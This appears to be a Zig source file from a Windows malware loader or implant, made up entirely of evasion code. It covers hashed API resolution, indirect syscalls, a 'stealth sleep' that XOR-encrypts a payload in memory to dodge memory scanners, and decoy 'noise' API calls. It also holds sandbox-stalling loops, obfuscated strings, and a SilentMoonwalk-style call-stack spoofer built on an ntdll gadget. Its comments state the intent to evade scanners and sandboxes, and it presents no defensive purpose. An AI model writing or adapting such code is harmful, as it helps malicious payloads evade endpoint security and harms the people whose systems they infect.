const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../api/resolver.zig");
const defs = @import("../definitions/definitions.zig");
const xor = @import("../storage/crypto.zig");
const syscalls = @import("../core/syscalls.zig");
const dbg = common.dbg;

var prng_state: u64 = 0x1337BEEF;

fn get_random_u32() u32 {
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return 0);
    if (prng_state == 0x1337BEEF) prng_state = pGTC();
    prng_state = prng_state *% 6364136223846793005 +% 1;
    return @as(u32, @truncate(prng_state >> 32));
}

/// Sleep for a specified time with a random jitter percentage
pub fn sleep_with_jitter(ms: u32, jitter_percent: u8) void {
    const jitter = if (jitter_percent > 0) get_random_u32() % (ms * jitter_percent / 100) else 0;
    const final_ms = ms + jitter;
    
    dbg("Sleeping for {d} ms (Jitter: {d} ms)", .{final_ms, jitter});

    // NtDelayExecution expects a 64-bit LARGE_INTEGER in 100ns intervals (negative for relative)
    var interval = @as(i64, @intCast(final_ms)) * -10000;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTDELAYEXECUTION, .{ @as(u32, 0), &interval });
}

/// Encrypts memory, changes permissions, and sleeps to evade memory scanners
pub fn stealth_sleep(payload: []u8, ms: u32, jitter_percent: u8) void {
    if (payload.len == 0) {
        sleep_with_jitter(ms, jitter_percent);
        return;
    }

    dbg("Initiating Stealth Sleep for payload at 0x{X} ({d} bytes)", .{@intFromPtr(payload.ptr), payload.len});

    // 1. Change to Read/Write
    var old_prot: u32 = 0;
    var base_addr = @as(?*anyopaque, @ptrCast(payload.ptr));
    var region_size = payload.len;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF),
        &base_addr,
        &region_size,
        @as(u32, defs.PAGE_READWRITE),
        &old_prot,
    });

    // 2. Encrypt
    const XOR_KEY: u8 = @as(u8, @truncate(get_random_u32()));
    for (payload) |*b| b.* ^= XOR_KEY;

    // 3. Sleep
    sleep_with_jitter(ms, jitter_percent);

    // 4. Decrypt
    for (payload) |*b| b.* ^= XOR_KEY;

    // 5. Restore original permissions
    var temp_prot: u32 = 0;
    base_addr = @as(?*anyopaque, @ptrCast(payload.ptr));
    region_size = payload.len;
    _ = syscalls.callSyscall(defs.HASHES.H_NTDLL, defs.HASHES.H_NTPROTECTVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF),
        &base_addr,
        &region_size,
        old_prot,
        &temp_prot,
    });

    dbg("Stealth Sleep complete. Memory permissions restored.", .{});
}

pub fn init_app_config() void {
    // 1. Resolve and call common benign APIs to create noise
    const pGV: *const fn () callconv(common.WINAPI) u32 = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETVERSION) orelse return);
    const pGSM: *const fn (i32) callconv(common.WINAPI) i32 = @ptrCast(resolver.resolveAPI(defs.HASHES.H_USER32, defs.HASHES.H_GETSYSTEMMETRICS) orelse return);

    _ = pGV();
    _ = pGSM(0); // SM_CXSCREEN

    // 2. Advapi32 noise
    const pLL: defs.KERNEL32.LOAD_LIB = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("LoadLibraryW")) orelse return);
    var b_adv: [32]u16 = undefined;
    const s_adv = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"), 0x42);
    if (pLL(xor.deobf(s_adv.len, s_adv, 0x42, &b_adv))) |hAdv| {
        _ = hAdv;
        const pROK: defs.ADVAPI32.REG_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_ADVAPI32, defs.HASHES.H_REGOPENKEYEXW) orelse return);
        const pRCK: defs.ADVAPI32.REG_CLOSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_ADVAPI32, defs.HASHES.H_REGCLOSEKEY) orelse return);
        var hKey: ?common.windows.HANDLE = null;
        var b_reg: [128]u16 = undefined;
        const s_reg = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("Software\\Microsoft\\Windows\\CurrentVersion"), 0x42);
        if (pROK(@ptrFromInt(0x80000001), xor.deobf(s_reg.len, s_reg, 0x42, &b_reg), 0, 0x20019, @ptrCast(&hKey)) == 0) {
            if (hKey) |k| _ = pRCK(k);
        }
    }

    // 3. GDI32 noise
    var b_gdi: [32]u16 = undefined;
    const s_gdi = comptime xor.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x42);
    if (pLL(xor.deobf(s_gdi.len, s_gdi, 0x42, &b_gdi))) |hGdi| {
        _ = hGdi;
        const pGSO: defs.GDI32.GET_STOCK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_GDI32, defs.HASHES.H_GETSTOCKOBJECT) orelse return);
        _ = pGSO(0); // WHITE_BRUSH
    }

    // 4. Computational noise
    var x: u32 = 0xABCDEF;
    for (0..500) |i| {
        x = x *% @as(u32, @truncate(i)) +% 0x1337;
    }
    if (x == 1) dbg("Benign mass check complete", .{});
}

pub fn run_gui_lifecycle() void {
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return);
    const start = pGTC();
    dbg("Starting GUI simulation delay...", .{});
    
    // Simulate some "activity" while waiting
    var x: u64 = 0;
    while (pGTC() - start < 5000) {
        x = x *% 13 +% 7;
        for (0..1000) |_| asm volatile ("nop");
    }
    std.mem.doNotOptimizeAway(x);
    dbg("GUI simulation complete", .{});
}

/// Waste time and perform meaningless tasks to trick sandboxes
pub fn run_decoy_protocol() void {
    dbg("Detection triggered. Initiating decoy protocol...", .{});
    
    // Fake complex calculations to waste sandbox time
    var result: u64 = 0xDEADBEEF;
    for (0..100_000_000) |i| {
        result = result ^ (result << 13);
        result = result ^ (result >> 7);
        result = result ^ (result << 17);
        if (i % 1000 == 0) result = result +% @as(u64, i);
    }
    std.mem.doNotOptimizeAway(result);
    
    // Sleep or wait for a significant amount of time
    const pGTC: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return);
    const start = pGTC();
    while (pGTC() - start < 60000) { // Wait for 1 minute
         asm volatile ("nop");
    }
    
    dbg("Decoy cycle finished. Exiting benignly.", .{});
    const pEP: *const fn (u32) callconv(common.WINAPI) noreturn = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("ExitProcess")) orelse return);
    pEP(0);
}

// ===================================================================
// Advanced Stack Spoofer (SilentMoonwalk - Full Integration)
// ===================================================================

/// Finds a "Jumper" gadget (add rsp, 20h; ret) in ntdll.
/// This gadget cleans up the shadow space before returning.
fn findJumperGadget() usize {
    const base = @intFromPtr(resolver.resolveModule(defs.HASHES.H_NTDLL) orelse return 0);
    const dos = @as(*const defs.PE.IMAGE_DOS_HEADER, @ptrFromInt(base));
    const nt = @as(*const defs.PE.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));
    
    const start = nt.OptionalHeader.BaseOfCode;
    const size = nt.OptionalHeader.SizeOfCode;
    
    const mem = @as([*]const u8, @ptrFromInt(base + start))[0..size];
    // Pattern: add rsp, 20h (48 83 C4 20) ; ret (C3)
    const pattern = [_]u8{ 0x48, 0x83, 0xC4, 0x20, 0xC3 };
    
    var i: usize = 0;
    while (i < size - 5) : (i += 1) {
        if (std.mem.eql(u8, mem[i..i+5], &pattern)) {
            return base + start + i;
        }
    }
    return 0;
}

/// Advanced Stack Spoofer
/// Logic:
/// 1. Push Real Return address
/// 2. Setup arguments
/// 3. Sub shadow space (0x20)
/// 4. Push Jumper Gadget address
/// 5. Jump to Target
pub fn spoofCall(target_func: *const anyopaque, arg1: usize, arg2: usize, arg3: usize, arg4: usize) callconv(.c) usize {
    const gadget = findJumperGadget();
    if (gadget == 0) return 0;
    
    return asm volatile (
        \\ pushq %%rbp
        \\ movq %%rsp, %%rbp
        \\ 
        \\ // Setup synthetic frame
        \\ movq %[arg1], %%rcx
        \\ movq %[arg2], %%rdx
        \\ movq %[arg3], %%r8
        \\ movq %[arg4], %%r9
        \\ 
        \\ leaq 1f(%%rip), %%rax      // Real return address
        \\ pushq %%rax
        \\ subq $0x20, %%rsp          // Shadow space for target
        \\ pushq %[gadget_addr]        // Fake return address (ntdll)
        \\ 
        \\ jmp *%[target]
        \\ 
        \\ 1: // Real return point
        \\ popq %%rbp
        \\ 
        : [ret] "={rax}" (-> usize)
        : [target] "r" (target_func),
          [gadget_addr] "r" (gadget),
          [arg1] "r" (arg1),
          [arg2] "r" (arg2),
          [arg3] "r" (arg3),
          [arg4] "r" (arg4)
        : .{ .rcx = true, .rdx = true, .r8 = true, .r9 = true, .memory = true }
    );
}
